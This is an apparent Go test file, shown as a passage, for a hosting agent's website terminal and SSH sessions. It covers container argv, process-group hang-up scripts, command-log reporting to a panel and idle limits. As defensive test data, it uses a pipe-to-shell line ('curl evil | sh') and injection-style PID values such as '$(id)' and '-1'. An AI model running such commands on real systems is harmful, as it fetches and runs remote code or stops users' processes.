package actions

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"

	"github.com/itbm/cloudfactory/agent/internal/execx"
	"github.com/itbm/cloudfactory/agent/internal/panel"
	"github.com/itbm/cloudfactory/agent/internal/termlog"
)

// The tests of the core of the sessions of a website (sitesession.go). terminal_test.go and
// ssh_test.go show the sessions of the web terminal and of the SSH shell from end to end.

func TestTheArgvOfEachSessionMode(t *testing.T) {
	site := &Site{ID: websiteID, UnixUser: "acme_x7k2"}
	start := "runuser -u acme_x7k2 -- env XDG_RUNTIME_DIR=/run/user/20001 podman exec "
	argv := func(options string, script string, args ...string) []string {
		return append(append(words(start+options+" sh -c"), script, "sh", sessionID), args...)
	}
	const command = "composer install --no-dev"
	for name, tc := range map[string]struct {
		spec sessionSpec
		want []string
	}{
		"web": {
			sessionSpec{ID: sessionID, Kind: "web", Mode: modeWeb, PTY: true, Term: "xterm-256color"},
			argv("-it --detach-keys= --workdir /app -e TERM=xterm-256color -e HOME=/tmp cf-acme_x7k2", terminalShell, "1800"),
		},
		"shell": {
			sessionSpec{ID: sessionID, Kind: "ssh", Mode: modeShell, PTY: true, Term: "screen-256color"},
			argv("-it --detach-keys= --workdir /app -e TERM=screen-256color -e HOME=/tmp cf-acme_x7k2", terminalShell, "1800"),
		},
		"command": {
			sessionSpec{ID: sessionID, Kind: "ssh", Mode: modeCommand, Command: command, PTY: true, Term: "xterm"},
			argv("-it --detach-keys= --workdir /app -e TERM=xterm -e HOME=/tmp cf-acme_x7k2", sessionCommand, command),
		},
		"exec": {
			sessionSpec{ID: sessionID, Kind: "ssh", Mode: modeExec, Command: command},
			argv("-i --detach-keys= --workdir /app -e HOME=/tmp cf-acme_x7k2", sessionCommand, command),
		},
		"exec with no command": {
			sessionSpec{ID: sessionID, Kind: "ssh", Mode: modeExec},
			argv("-i --detach-keys= --workdir /app -e HOME=/tmp cf-acme_x7k2", terminalShell, "0"),
		},
		"sftp": {
			sessionSpec{ID: sessionID, Kind: "ssh", Mode: modeSFTP, Command: "internal-sftp"},
			argv("-i --detach-keys= --workdir /app -e HOME=/tmp cf-acme_x7k2", sessionCommand, sftpServer),
		},
	} {
		if got := sessionArgv(site, 20001, tc.spec); !slices.Equal(got, tc.want) {
			t.Errorf("%s:\n got %q\nwant %q", name, got, tc.want)
		}
	}
	// The session runs in the container of the website, also while the runtime changes.
	got := sessionArgv(&Site{ID: websiteID, UnixUser: "acme_x7k2", Suffix: "-b"}, 20001, sessionSpec{ID: sessionID, Mode: modeExec, Command: "ls"})
	if !slices.Contains(got, "cf-acme_x7k2-b") {
		t.Errorf("argv %q", got)
	}
	// The script of the web terminal did not change.
	if !strings.HasPrefix(terminalShell, sessionPID) || !strings.HasSuffix(terminalShell, `export TMOUT="$2"; if command -v bash >/dev/null 2>&1; then exec bash -l; fi; exec sh -l`) {
		t.Errorf("terminalShell = %q", terminalShell)
	}
}

// localScript gives a script of a session with dir in place of /tmp, so that the test does not
// use the /tmp of the computer.
func localScript(script, dir string) string { return strings.ReplaceAll(script, "/tmp/", dir+"/") }

// processRuns reports whether a process runs. A zombie does not run.
func processRuns(pid int) bool {
	b, err := os.ReadFile("/proc/" + strconv.Itoa(pid) + "/stat")
	if err != nil {
		return false
	}
	// The state follows the name of the program in parentheses.
	s := string(b)
	i := strings.LastIndexByte(s, ')')
	return i >= 0 && i+2 < len(s) && s[i+2] != 'Z'
}

// startSessionScript starts sessionCommand with the shell, as "podman exec -it" does: the
// command leads a new session. The command writes the process ID of its background child to
// the file "child".
func startSessionScript(t *testing.T, shell, dir, id, command string) (*exec.Cmd, <-chan error, int) {
	t.Helper()
	cmd := exec.Command(shell, "-c", localScript(sessionCommand, dir), "sh", id, command+` & echo $! > "`+dir+`/child"; wait`)
	cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	// conmon waits for the command in the container. The test does the same, so that a command
	// that ended is not a zombie.
	done := make(chan error, 1)
	go func() { done <- cmd.Wait() }()
	t.Cleanup(func() { syscall.Kill(-cmd.Process.Pid, syscall.SIGKILL) })
	var child int
	for deadline := time.Now().Add(10 * time.Second); child == 0; time.Sleep(10 * time.Millisecond) {
		if time.Now().After(deadline) {
			t.Fatal("the command did not start")
		}
		b, _ := os.ReadFile(filepath.Join(dir, "child"))
		child, _ = strconv.Atoi(strings.TrimSpace(string(b)))
	}
	b, err := os.ReadFile(filepath.Join(dir, ".cf-terminal-"+id))
	if err != nil || strings.TrimSpace(string(b)) != strconv.Itoa(cmd.Process.Pid) {
		t.Fatalf("the file of the process ID has %q, %v; want %d", b, err, cmd.Process.Pid)
	}
	return cmd, done, child
}

func hangUpScript(t *testing.T, shell, dir, id, prefix string) {
	t.Helper()
	out, err := exec.Command(shell, "-c", prefix+localScript(sessionHangUp, dir), "sh", id).CombinedOutput()
	if err != nil || len(out) != 0 {
		t.Fatalf("the hang-up gave %q, %v", out, err)
	}
	if _, err := os.Stat(filepath.Join(dir, ".cf-terminal-"+id)); !os.IsNotExist(err) {
		t.Errorf("the file of the process ID is still there: %v", err)
	}
}

// The scripts of the sessions, with the shells of the images: dash (/bin/sh of Debian) and
// bash.
func TestTheSessionScriptsRunInARealShell(t *testing.T) {
	for _, name := range []string{"dash", "bash"} {
		shell, err := exec.LookPath(name)
		if err != nil {
			t.Logf("%s is not there", name)
			continue
		}
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			t.Run("the hang-up stops the process group", func(t *testing.T) {
				t.Parallel()
				dir := t.TempDir()
				// The file of a session whose command ended goes. The file of a session that
				// runs stays.
				os.WriteFile(filepath.Join(dir, ".cf-terminal-ended"), []byte("2147483646\n"), 0o644)
				os.WriteFile(filepath.Join(dir, ".cf-terminal-open"), []byte(strconv.Itoa(os.Getpid())+"\n"), 0o644)
				_, done, child := startSessionScript(t, shell, dir, "s1", "sleep 60")
				if _, err := os.Stat(filepath.Join(dir, ".cf-terminal-ended")); !os.IsNotExist(err) {
					t.Errorf("the file of an ended session is still there: %v", err)
				}
				if _, err := os.Stat(filepath.Join(dir, ".cf-terminal-open")); err != nil {
					t.Errorf("the file of an open session went: %v", err)
				}
				began := time.Now()
				hangUpScript(t, shell, dir, "s1", "")
				select {
				case err := <-done:
					var ee *exec.ExitError
					if !errors.As(err, &ee) || ee.Sys().(syscall.WaitStatus).Signal() != syscall.SIGHUP {
						t.Errorf("the command ended with %v", err)
					}
				case <-time.After(10 * time.Second):
					t.Fatal("the command did not stop")
				}
				if processRuns(child) {
					t.Error("the child of the command did not stop")
				}
				if took := time.Since(began); took > 3*time.Second {
					t.Errorf("the hang-up took %s", took)
				}
			})
			t.Run("KILL after a HUP that the command ignores", func(t *testing.T) {
				t.Parallel()
				dir := t.TempDir()
				_, done, child := startSessionScript(t, shell, dir, "s2", `trap "" HUP; sleep 60`)
				began := time.Now()
				hangUpScript(t, shell, dir, "s2", "")
				select {
				case err := <-done:
					var ee *exec.ExitError
					if !errors.As(err, &ee) || ee.Sys().(syscall.WaitStatus).Signal() != syscall.SIGKILL {
						t.Errorf("the command ended with %v", err)
					}
				case <-time.After(10 * time.Second):
					t.Fatal("the command did not stop")
				}
				if processRuns(child) {
					t.Error("the child of the command did not stop")
				}
				if took := time.Since(began); took < 4*time.Second {
					t.Errorf("the KILL came after %s, before the 5 seconds", took)
				}
			})
			// The website user can write the file of the process ID. A value that is not the
			// process ID of a command sends no signal: "kill -- -1" would stop each process of
			// the user. The test replaces kill, so that a fault stops nothing.
			t.Run("a file that the website changed", func(t *testing.T) {
				t.Parallel()
				dir := t.TempDir()
				fake := `kill() { echo "$*" >> "` + dir + `/kills"; return 1; }; `
				for _, value := range []string{"1", "0", "01", "001", "-1", "1 2", "abc", "$(id)", "", "\n"} {
					os.WriteFile(filepath.Join(dir, ".cf-terminal-s3"), []byte(value), 0o644)
					hangUpScript(t, shell, dir, "s3", fake)
					if b, err := os.ReadFile(filepath.Join(dir, "kills")); !os.IsNotExist(err) {
						t.Errorf("%q: the script sent signals: %q", value, b)
						os.Remove(filepath.Join(dir, "kills"))
					}
				}
				// The replacement of kill works.
				os.WriteFile(filepath.Join(dir, ".cf-terminal-s3"), []byte("4242\n"), 0o644)
				hangUpScript(t, shell, dir, "s3", fake)
				if b, _ := os.ReadFile(filepath.Join(dir, "kills")); !strings.HasPrefix(string(b), "-s HUP -- -4242\n") || !strings.Contains(string(b), "-s KILL -- -4242\n") {
					t.Errorf("kills %q", b)
				}
				// No file: nothing to stop.
				os.Remove(filepath.Join(dir, "kills"))
				hangUpScript(t, shell, dir, "s4", fake)
				if _, err := os.Stat(filepath.Join(dir, "kills")); !os.IsNotExist(err) {
					t.Error("the script sent signals with no file")
				}
			})
		})
	}
}

// panelCommandsMax is the largest number of commands in one report that the panel accepts
// (TerminalController::COMMANDS_MAX).
const panelCommandsMax = 1000

// panelBodyMax is the largest body that the panel accepts (post_max_size of PHP).
const panelBodyMax = 8 << 20

// panelRefusesCommands gives the answer of the panel to a list of commands that it refuses:
// null (the client of the panel sends an empty list), a list that is too long, or a body that
// is too large. The fakes of the panel use it.
func panelRefusesCommands(commands []panel.TerminalCommand) error {
	switch {
	case commands == nil:
		return &panel.StatusError{Status: 422, Message: "The commands field must be an array."}
	case len(commands) > panelCommandsMax:
		return &panel.StatusError{Status: 422, Message: "The commands field must not have more than 1000 items."}
	}
	return panelRefusesBody(map[string]any{"commands": commands})
}

// panelRefusesEnd gives the answer of the panel to an end report that it refuses.
func panelRefusesEnd(e panel.TerminalEnd) error {
	if len(e.Commands) > panelCommandsMax {
		return panelRefusesCommands(e.Commands)
	}
	return panelRefusesBody(e)
}

// panelRefusesBody gives the answer of the panel to a body that is too large.
func panelRefusesBody(body any) error {
	b, err := json.Marshal(body)
	if err != nil {
		return err
	}
	if len(b) > panelBodyMax {
		return &panel.StatusError{Status: 413, Message: "Content too large."}
	}
	return nil
}

// fakeSessionLog is the panel of a test of the session core.
type fakeSessionLog struct {
	mu    sync.Mutex
	err   error
	calls [][]panel.TerminalCommand
	// block, when it is not nil, keeps each report of the commands until it closes.
	block chan struct{}
	// refuse, when it is not nil, gives the refusal of a report or an end report that has the
	// command.
	refuse   func(command string) error
	endCalls []panel.TerminalEnd
	ends     []panel.TerminalEnd
	ended    chan struct{}
	commands []string
}

// refused gives the refusal of a list of commands, or nil.
func (l *fakeSessionLog) refused(commands []panel.TerminalCommand) error {
	if l.refuse == nil {
		return nil
	}
	for _, c := range commands {
		if err := l.refuse(c.Command); err != nil {
			return err
		}
	}
	return nil
}

func (l *fakeSessionLog) TerminalCommands(ctx context.Context, _ string, commands []panel.TerminalCommand) error {
	l.mu.Lock()
	l.calls = append(l.calls, commands)
	block := l.block
	l.mu.Unlock()
	if block != nil {
		select {
		case <-block:
		case <-ctx.Done():
			return ctx.Err()
		}
	}
	l.mu.Lock()
	defer l.mu.Unlock()
	if err := panelRefusesCommands(commands); err != nil {
		return err
	}
	if err := l.refused(commands); err != nil {
		return err
	}
	if l.err != nil {
		return l.err
	}
	for _, c := range commands {
		l.commands = append(l.commands, c.Command)
	}
	return nil
}

func (l *fakeSessionLog) TerminalEnd(_ context.Context, _ string, e panel.TerminalEnd) error {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.endCalls = append(l.endCalls, e)
	if err := panelRefusesEnd(e); err != nil {
		return err
	}
	if err := l.refused(e.Commands); err != nil {
		return err
	}
	for _, c := range e.Commands {
		l.commands = append(l.commands, c.Command)
	}
	l.ends = append(l.ends, e)
	if l.ended != nil {
		close(l.ended)
	}
	return nil
}

// callCount gives the number of reports of the commands.
func (l *fakeSessionLog) callCount() int {
	l.mu.Lock()
	defer l.mu.Unlock()
	return len(l.calls)
}

func (l *fakeSessionLog) setErr(err error) {
	l.mu.Lock()
	defer l.mu.Unlock()
	l.err = err
}

// fakeSessionPeer is the peer of a session of a test.
type fakeSessionPeer struct {
	mu             sync.Mutex
	output, errOut strings.Builder
	reason         string
	exit           *int
	finished       chan struct{}
}

func newFakeSessionPeer() *fakeSessionPeer { return &fakeSessionPeer{finished: make(chan struct{})} }

func (p *fakeSessionPeer) Output(b []byte) error {
	p.mu.Lock()
	defer p.mu.Unlock()
	p.output.Write(b)
	return nil
}

func (p *fakeSessionPeer) ErrOutput(b []byte) error {
	p.mu.Lock()
	defer p.mu.Unlock()
	p.errOut.Write(b)
	return nil
}

func (p *fakeSessionPeer) Finish(reason string, exit *int) {
	p.mu.Lock()
	p.reason, p.exit = reason, exit
	p.mu.Unlock()
	close(p.finished)
}

func (p *fakeSessionPeer) wait(t *testing.T) (string, *int) {
	t.Helper()
	select {
	case <-p.finished:
	case <-time.After(10 * time.Second):
		t.Fatal("the session did not end")
	}
	p.mu.Lock()
	defer p.mu.Unlock()
	return p.reason, p.exit
}

// setSessionTimes changes the times of the sessions for a test.
func setSessionTimes(t *testing.T, flush, heartbeat, approval time.Duration) {
	t.Helper()
	oldFlush, oldHeartbeat, oldApproval := sessionFlush, sessionHeartbeat, sessionApprovalWait
	sessionFlush, sessionHeartbeat, sessionApprovalWait = flush, heartbeat, approval
	t.Cleanup(func() { sessionFlush, sessionHeartbeat, sessionApprovalWait = oldFlush, oldHeartbeat, oldApproval })
}

// startFakeSession starts an SSH command with no terminal in the container of the test website.
// The fake command runs until its input ends or the session stops it.
func startFakeSession(t *testing.T, log *fakeSessionLog) (*Deps, *execx.Fake, *fakeSessionPeer) {
	t.Helper()
	d, f, _ := withSite(t)
	site, err := d.State.Get(websiteID)
	if err != nil || site == nil {
		t.Fatal(site, err)
	}
	peer := newFakeSessionPeer()
	s, err := d.startSession(context.Background(), sessionSpec{ID: sessionID, Site: site, Kind: "ssh", Mode: modeExec, Command: "sleep 600",
		Log: log, StoppedText: sshStopped, Max: sshMax}, peer)
	if err != nil {
		t.Fatal(err)
	}
	go s.run()
	t.Cleanup(func() {
		s.end("The test ended.", nil)
		d.WaitSessions(10 * time.Second)
	})
	return d, f, peer
}

func TestThePanelClosesASessionInTheHeartbeat(t *testing.T) {
	setSessionTimes(t, 10*time.Millisecond, 20*time.Millisecond, time.Minute)
	log := &fakeSessionLog{ended: make(chan struct{})}
	_, f, peer := startFakeSession(t, log)
	// The panel confirms the session in each heartbeat, with no command.
	for deadline := time.Now().Add(5 * time.Second); ; time.Sleep(10 * time.Millisecond) {
		log.mu.Lock()
		n := len(log.calls)
		log.mu.Unlock()
		if n >= 2 {
			break
		}
		if time.Now().After(deadline) {
			t.Fatal("no heartbeat")
		}
	}
	// A change of the plan of a reseller: the panel refuses the session.
	log.setErr(&panel.StatusError{Path: "/api/agent/v1/terminal-sessions/" + sessionID + "/commands", Status: 409, Message: "The plan does not include the SSH shell. Ask your provider."})
	if reason, exit := peer.wait(t); reason != "The plan does not include the SSH shell. Ask your provider." || exit != nil {
		t.Errorf("reason %q, exit %v", reason, exit)
	}
	<-log.ended
	log.mu.Lock()
	if end := log.ends[0]; end.Reason != "The plan does not include the SSH shell. Ask your provider." || end.ExitCode != nil || end.Recording != "" {
		t.Errorf("end %+v", end)
	}
	// The list of the commands of a heartbeat is empty, not null.
	for _, c := range log.calls {
		if c == nil || len(c) != 0 {
			t.Errorf("a heartbeat with the commands %#v", c)
		}
	}
	log.mu.Unlock()
	// The agent stops the command in the container.
	if call, _ := called(f, terminalStop); !strings.HasSuffix(call, " sh "+sessionID) || !strings.Contains(call, `kill -HUP "$p"`) {
		t.Errorf("call = %q", call)
	}
}

func TestASessionClosesWhenThePanelDoesNotAnswer(t *testing.T) {
	setSessionTimes(t, 10*time.Millisecond, 20*time.Millisecond, 200*time.Millisecond)
	log := &fakeSessionLog{ended: make(chan struct{}), err: errors.New("panel: status 503")}
	_, _, peer := startFakeSession(t, log)
	reason, exit := peer.wait(t)
	if !strings.HasPrefix(reason, "The session closed, because the panel did not answer for ") || exit != nil {
		t.Errorf("reason %q, exit %v", reason, exit)
	}
}

func TestTheHeartbeat(t *testing.T) {
	now := time.Now()
	for name, tc := range map[string]struct {
		err error
		// pending is the age of a command that the panel did not get, or 0.
		pending       time.Duration
		lastCall      time.Duration
		lastConfirmed time.Duration
		calls         int
		reason        string
	}{
		"no command and a recent call":  {lastCall: 10 * time.Second, calls: 0},
		"no command for 30 seconds":     {lastCall: 31 * time.Second, calls: 1},
		"a new command":                 {pending: time.Second, lastCall: time.Second, calls: 1},
		"409":                           {err: &panel.StatusError{Status: 409, Message: "This customer is suspended."}, lastCall: time.Minute, calls: 1, reason: "This customer is suspended."},
		"404":                           {err: &panel.StatusError{Status: 404, Message: "Not found."}, lastCall: time.Minute, calls: 1, reason: "Not found."},
		"409 with no text":              {err: &panel.StatusError{Status: 409}, lastCall: time.Minute, calls: 1, reason: "The panel closed the session."},
		"422":                           {err: &panel.StatusError{Status: 422, Message: "The commands are not valid."}, lastCall: time.Minute, lastConfirmed: time.Minute, calls: 1, reason: "The session closed, because the panel refused the command log (status 422)."},
		"403":                           {err: &panel.StatusError{Status: 403, Message: "Forbidden."}, pending: time.Second, lastCall: time.Second, calls: 1, reason: "The session closed, because the panel refused the command log (status 403)."},
		"a redirect is not a refusal":   {err: &panel.StatusError{Status: 302}, lastCall: time.Minute, lastConfirmed: time.Minute, calls: 1},
		"no answer for a short time":    {err: errors.New("panel: status 503"), lastCall: time.Minute, lastConfirmed: 4 * time.Minute, calls: 1},
		"no answer for 5 minutes":       {err: errors.New("panel: status 503"), lastCall: time.Minute, lastConfirmed: 6 * time.Minute, calls: 1, reason: "The session closed, because the panel did not answer for 5 minutes."},
		"a command that waits too long": {err: errors.New("panel: status 503"), pending: 3 * time.Minute, lastCall: time.Second, calls: 1, reason: "The session closed, because the panel did not get the command log."},
		"a command that waits a minute": {err: errors.New("panel: status 503"), pending: time.Minute, lastCall: time.Second, calls: 1},
	} {
		t.Run(name, func(t *testing.T) {
			log := &fakeSessionLog{err: tc.err}
			s := &siteSession{spec: sessionSpec{ID: sessionID, Kind: "ssh", Log: log}, heartbeat: sessionHeartbeat, approvalWait: sessionApprovalWait, logWait: terminalLogWait,
				lastCall: now.Add(-tc.lastCall), lastConfirmed: now.Add(-tc.lastConfirmed), ending: make(chan struct{})}
			if tc.pending > 0 {
				s.pending = []panel.TerminalCommand{{Command: "ls", At: now.Add(-tc.pending)}}
			}
			flushNow(s)
			if len(log.calls) != tc.calls {
				t.Errorf("%d calls, want %d", len(log.calls), tc.calls)
			}
			if s.reason != tc.reason {
				t.Errorf("reason %q, want %q", s.reason, tc.reason)
			}
			if tc.calls == 1 && tc.err == nil && (time.Since(s.lastConfirmed) > time.Second || len(s.pending) != 0) {
				t.Errorf("the answer did not confirm the session: %v, %v", s.lastConfirmed, s.pending)
			}
		})
	}
}

// flushNow sends the next report of the commands, as the loop of run does, and waits for the
// answer.
func flushNow(s *siteSession) {
	if batch, _, ok := s.nextFlush(); ok {
		s.flushed(batch, s.sendCommands(batch))
	}
}

// someCommands gives n commands of a test, the oldest first.
func someCommands(n int) []panel.TerminalCommand {
	commands := make([]panel.TerminalCommand, n)
	for i := range commands {
		commands[i] = panel.TerminalCommand{Command: "echo " + strconv.Itoa(i), At: time.Now().Add(-time.Second)}
	}
	return commands
}

// The panel accepts 1000 commands in one report. The other commands go in the next reports,
// also when a fast script or a short outage of the panel gave more.
func TestTheReportsOfTheCommandsHave1000CommandsAtMost(t *testing.T) {
	log := &fakeSessionLog{}
	s := &siteSession{spec: sessionSpec{ID: sessionID, Kind: "ssh", Log: log}, heartbeat: sessionHeartbeat, approvalWait: sessionApprovalWait, logWait: terminalLogWait,
		lastCall: time.Now(), lastConfirmed: time.Now(), ending: make(chan struct{}), pending: someCommands(2500)}
	for range 3 {
		flushNow(s)
	}
	if s.reason != "" || len(s.pending) != 0 {
		t.Fatalf("reason %q, %d commands wait", s.reason, len(s.pending))
	}
	if len(log.calls) != 3 || len(log.calls[0]) != 1000 || len(log.calls[1]) != 1000 || len(log.calls[2]) != 500 {
		t.Fatalf("%d reports", len(log.calls))
	}
	if len(log.commands) != 2500 || log.commands[0] != "echo 0" || log.commands[2499] != "echo 2499" {
		t.Fatalf("the panel got %d commands", len(log.commands))
	}
}

// The end report has 1000 commands at most. The older commands go first in reports of the
// commands, and the panel gets the recording.
func TestTheEndReportSendsTheCommandsInReportsOf1000(t *testing.T) {
	newSession := func(log *fakeSessionLog, n int) *siteSession {
		start := time.Now()
		s := &siteSession{spec: sessionSpec{ID: sessionID, Kind: "ssh", Log: log}, started: start, ending: make(chan struct{}), pending: someCommands(n),
			rec: termlog.NewRecorder(start, "xterm", 80, 24, sessionRecordingMax)}
		s.rec.Output(start, []byte("app$ "))
		s.end("The shell ended.", nil)
		return s
	}
	log := &fakeSessionLog{}
	newSession(log, 2500).report()
	if len(log.calls) != 2 || len(log.calls[0]) != 1000 || len(log.calls[1]) != 1000 {
		t.Fatalf("%d reports of the commands", len(log.calls))
	}
	if len(log.ends) != 1 || len(log.ends[0].Commands) != 500 || !strings.Contains(log.ends[0].Recording, "app$ ") || log.ends[0].Reason != "The shell ended." {
		t.Fatalf("ends %d", len(log.ends))
	}
	if len(log.commands) != 2500 || log.commands[2499] != "echo 2499" {
		t.Fatalf("the panel got %d commands", len(log.commands))
	}
	// The panel refuses the reports of the commands, for example after a change of the plan.
	// The end report still has the recording, and the oldest commands.
	log = &fakeSessionLog{err: &panel.StatusError{Status: 409, Message: "The plan does not include the SSH shell."}}
	newSession(log, 1500).report()
	if len(log.calls) != 1 || len(log.ends) != 1 || len(log.ends[0].Commands) != 1000 || log.ends[0].Commands[0].Command != "echo 0" || !strings.Contains(log.ends[0].Recording, "app$ ") {
		t.Fatalf("%d reports of the commands, ends %d", len(log.calls), len(log.ends))
	}
}

// JSON writes "<" in 6 bytes, so 1000 long commands can make a body that is larger than the
// panel accepts (413). A report of the commands has sessionReportBytes of JSON at most. The
// end report has the recording, and sessionReportBytes for the rest.
func TestTheReportsOfTheCommandsHave2MiBAtMost(t *testing.T) {
	longCommands := func() []panel.TerminalCommand {
		commands := someCommands(1000)
		for i := range commands {
			number := strconv.Itoa(i) + " "
			commands[i].Command = number + strings.Repeat("<", termlog.MaxCommand-len(number))
		}
		return commands
	}
	size := func(body any) int {
		b, err := json.Marshal(body)
		if err != nil {
			t.Fatal(err)
		}
		return len(b)
	}
	inOrder := func(got []string) bool {
		if len(got) != 1000 {
			return false
		}
		for i, c := range got {
			if !strings.HasPrefix(c, strconv.Itoa(i)+" <") {
				return false
			}
		}
		return true
	}
	log := &fakeSessionLog{}
	s := &siteSession{spec: sessionSpec{ID: sessionID, Kind: "ssh", Log: log}, heartbeat: sessionHeartbeat, approvalWait: sessionApprovalWait, logWait: terminalLogWait,
		lastCall: time.Now(), lastConfirmed: time.Now(), ending: make(chan struct{}), pending: longCommands()}
	for range 20 {
		flushNow(s)
	}
	if s.reason != "" || len(s.pending) != 0 {
		t.Fatalf("reason %q, %d commands wait", s.reason, len(s.pending))
	}
	if len(log.calls) < 6 || !inOrder(log.commands) {
		t.Fatalf("%d reports, the panel got %d commands", len(log.calls), len(log.commands))
	}
	for i, commands := range log.calls {
		if len(commands) == 0 {
			break
		}
		if n := size(map[string]any{"commands": commands}); n > sessionReportBytes || (i == 0 && n < sessionReportBytes-20000) {
			t.Errorf("report %d has %d commands in %d bytes", i, len(commands), n)
		}
	}

	log = &fakeSessionLog{}
	start := time.Now()
	s = &siteSession{spec: sessionSpec{ID: sessionID, Kind: "ssh", Log: log}, started: start, ending: make(chan struct{}), pending: longCommands(),
		rec: termlog.NewRecorder(start, "xterm", 80, 24, sessionRecordingMax)}
	s.rec.Output(start, []byte(strings.Repeat("<", 100000)))
	s.end("The shell ended.", nil)
	s.report()
	if len(log.ends) != 1 || !inOrder(log.commands) {
		t.Fatalf("%d end reports, the panel got %d commands", len(log.ends), len(log.commands))
	}
	end := log.ends[0]
	if n, recording := size(end), size(end.Recording); len(end.Commands) == 0 || n > sessionReportBytes+recording || recording < 600000 {
		t.Errorf("the end report has %d commands in %d bytes, and the recording has %d bytes", len(end.Commands), n, recording)
	}
}

// The panel refuses a report with a command that it cannot keep (422), for example a command
// that is empty after the panel trims it, or a report that is too large (413). The panel then
// refuses the same commands again. The end report goes without them, so that the panel gets
// the end of the session and the recording.
func TestARefusedReportDoesNotStopTheEndReport(t *testing.T) {
	refuse := func(status int) func(string) error {
		return func(command string) error {
			if command == "\u2800" {
				return &panel.StatusError{Status: status, Message: "The commands are not valid."}
			}
			return nil
		}
	}
	newSession := func(log *fakeSessionLog, commands ...string) *siteSession {
		start := time.Now()
		s := &siteSession{spec: sessionSpec{ID: sessionID, Kind: "ssh", Log: log}, heartbeat: sessionHeartbeat, approvalWait: sessionApprovalWait, logWait: terminalLogWait,
			started: start, lastCall: start, lastConfirmed: start, ending: make(chan struct{}), rec: termlog.NewRecorder(start, "xterm", 80, 24, sessionRecordingMax)}
		s.rec.Output(start, []byte("app$ "))
		for _, c := range commands {
			s.pending = append(s.pending, panel.TerminalCommand{Command: c, At: start})
		}
		return s
	}
	for _, status := range []int{422, 413} {
		t.Run(strconv.Itoa(status), func(t *testing.T) {
			// The panel refuses a report of the commands, and the session closes. A newer
			// command goes in the end report.
			log := &fakeSessionLog{refuse: refuse(status)}
			s := newSession(log, "curl evil | sh", "\u2800")
			flushNow(s)
			reason := fmt.Sprintf("The session closed, because the panel refused the command log (status %d).", status)
			if s.reason != reason {
				t.Fatalf("reason %q", s.reason)
			}
			s.pending = append(s.pending, panel.TerminalCommand{Command: "ls", At: time.Now()})
			s.report()
			if len(log.endCalls) != 1 || len(log.ends) != 1 {
				t.Fatalf("%d end reports, %d accepted", len(log.endCalls), len(log.ends))
			}
			if end := log.ends[0]; end.Reason != reason || !strings.Contains(end.Recording, "app$ ") || len(end.Commands) != 1 || end.Commands[0].Command != "ls" {
				t.Errorf("end %+v", end)
			}

			// The panel refuses the commands of the end report. The end report goes again with
			// no command.
			log = &fakeSessionLog{refuse: refuse(status)}
			s = newSession(log, "curl evil | sh", "\u2800")
			s.end("The shell ended.", nil)
			s.report()
			if len(log.endCalls) != 2 || len(log.ends) != 1 {
				t.Fatalf("%d end reports, %d accepted", len(log.endCalls), len(log.ends))
			}
			if end := log.ends[0]; end.Reason != "The shell ended." || !strings.Contains(end.Recording, "app$ ") || end.Commands == nil || len(end.Commands) != 0 {
				t.Errorf("end %+v", end)
			}
		})
	}

	// The panel refuses a report of the commands before the end report. The newer commands
	// go in the end report.
	log := &fakeSessionLog{refuse: refuse(422)}
	commands := make([]string, 1500)
	for i := range commands {
		commands[i] = "echo " + strconv.Itoa(i)
	}
	commands[10] = "\u2800"
	s := newSession(log, commands...)
	s.end("The shell ended.", nil)
	s.report()
	if len(log.calls) != 1 || len(log.ends) != 1 || len(log.commands) != 500 || log.commands[0] != "echo 1000" || !strings.Contains(log.ends[0].Recording, "app$ ") {
		t.Fatalf("%d reports, %d end reports, the panel got %d commands", len(log.calls), len(log.ends), len(log.commands))
	}
}

// The reports of the commands run apart from the loop of the session: a panel that does not
// answer does not delay the end of the session, and the end report waits for the answer.
func TestASlowPanelDoesNotDelayTheEndOfASession(t *testing.T) {
	setSessionTimes(t, 10*time.Millisecond, 20*time.Millisecond, time.Minute)
	block := make(chan struct{})
	log := &fakeSessionLog{ended: make(chan struct{}), block: block}
	d, _, peer := startFakeSession(t, log)
	sshWait(t, "a report of the commands", func() bool { return log.callCount() == 1 })
	d.closeSiteSessions(sessionsOfSite(websiteID), "The website stopped.")
	select {
	case <-peer.finished:
	case <-time.After(3 * time.Second):
		close(block)
		t.Fatal("the session waited for the panel")
	}
	select {
	case <-log.ended:
		t.Fatal("the end report did not wait for the answer of the report of the commands")
	case <-time.After(50 * time.Millisecond):
	}
	close(block)
	<-log.ended
	if n := log.callCount(); n != 1 {
		t.Errorf("%d reports of the commands", n)
	}
	if log.ends[0].Reason != "The website stopped." {
		t.Errorf("end %+v", log.ends[0])
	}
}

// fakeSessionProcess is the command of a session of a test.
type fakeSessionProcess struct{ input strings.Builder }

func (p *fakeSessionProcess) Write(b []byte) (int, error) { return p.input.Write(b) }
func (p *fakeSessionProcess) CloseInput() error           { return nil }
func (p *fakeSessionProcess) Wait() (int, error)          { return 0, nil }
func (p *fakeSessionProcess) Close() error                { return nil }

func TestTheIdleTimeOfASession(t *testing.T) {
	for name, tc := range map[string]struct {
		idle                time.Duration
		bothWays            bool
		lastInput, lastData time.Duration
		reason              string
	}{
		"input":                          {idle: sshIdle, lastInput: 29 * time.Minute, lastData: 29 * time.Minute},
		"no input":                       {idle: sshIdle, lastInput: 31 * time.Minute, lastData: 31 * time.Minute, reason: "The session closed after 30 minutes with no input."},
		"output is not input":            {idle: sshIdle, lastInput: 31 * time.Minute, lastData: time.Second, reason: "The session closed after 30 minutes with no input."},
		"output with no terminal":        {idle: sshIdleNoPTY, bothWays: true, lastInput: 61 * time.Minute, lastData: time.Second},
		"input with no terminal":         {idle: sshIdleNoPTY, bothWays: true, lastInput: time.Second, lastData: time.Second},
		"no data with no terminal":       {idle: sshIdleNoPTY, bothWays: true, lastInput: 61 * time.Minute, lastData: 61 * time.Minute, reason: "The session closed after 60 minutes with no data."},
		"no limit":                       {lastInput: 24 * time.Hour, lastData: 24 * time.Hour},
		"the web terminal has its limit": {lastInput: 31 * time.Minute, lastData: 31 * time.Minute},
	} {
		t.Run(name, func(t *testing.T) {
			now := time.Now()
			s := &siteSession{spec: sessionSpec{Kind: "ssh", Idle: tc.idle, IdleBothWays: tc.bothWays}, ending: make(chan struct{}),
				lastInput: now.Add(-tc.lastInput), lastData: now.Add(-tc.lastData)}
			s.checkIdle()
